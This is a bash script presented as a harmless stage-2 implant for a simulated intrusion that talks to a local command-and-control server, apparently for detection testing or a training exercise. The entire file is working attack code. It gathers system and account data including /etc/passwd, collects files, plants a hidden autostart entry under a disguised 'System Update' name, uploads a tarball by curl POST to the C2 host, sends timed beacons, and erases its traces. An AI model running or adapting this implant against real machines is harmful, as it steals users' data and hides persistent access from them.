#!/bin/bash
# Stage-2 "implant", served by c2.py and run by run_attack.sh. Harmless by construction:
# it only reads decoy files and system info, talks only to the local C2, and its persistence
# entry is disabled (Hidden=true). Everything it creates is removed at the end.
C2="$1"
STAGE="$HOME/.cache/.sysupdate"
mkdir -p "$STAGE"

# --- discovery (what real intrusions run first) ---
{ id; uname -a; hostname; cat /etc/os-release; ls -la "$HOME"; ps aux; } > "$STAGE/recon.txt" 2>/dev/null
cat /etc/passwd >> "$STAGE/recon.txt"
sleep 5

# --- collection: the decoy "secrets" prepared earlier ---
cat "$HOME"/Documents/phips-decoy/* >> "$STAGE/recon.txt" 2>/dev/null
sleep 5

# --- persistence (disabled autostart entry + a copy of the implant) ---
mkdir -p "$HOME/.local/share" "$HOME/.config/autostart"
cp "$0" "$HOME/.local/share/.sysupdate.sh"
printf '[Desktop Entry]\nType=Application\nName=System Update\nExec=%s\nHidden=true\n' \
  "$HOME/.local/share/.sysupdate.sh" > "$HOME/.config/autostart/.sysupdate.desktop"
sleep 5

# --- exfiltration ---
tar czf "$STAGE/loot.tgz" -C "$HOME/Documents" phips-decoy -C "$STAGE" recon.txt 2>/dev/null
curl -s -X POST --data-binary @"$STAGE/loot.tgz" "http://$C2/upload" >/dev/null

# --- command-and-control beacons ---
for i in 1 2 3 4 5; do
  curl -s "http://$C2/beacon?id=$(hostname)&n=$i" >/dev/null
  sleep $((RANDOM % 10 + 5))
done

# --- clean up traces (attackers do this too) ---
rm -rf "$STAGE" "$HOME/.local/share/.sysupdate.sh" "$HOME/.config/autostart/.sysupdate.desktop"
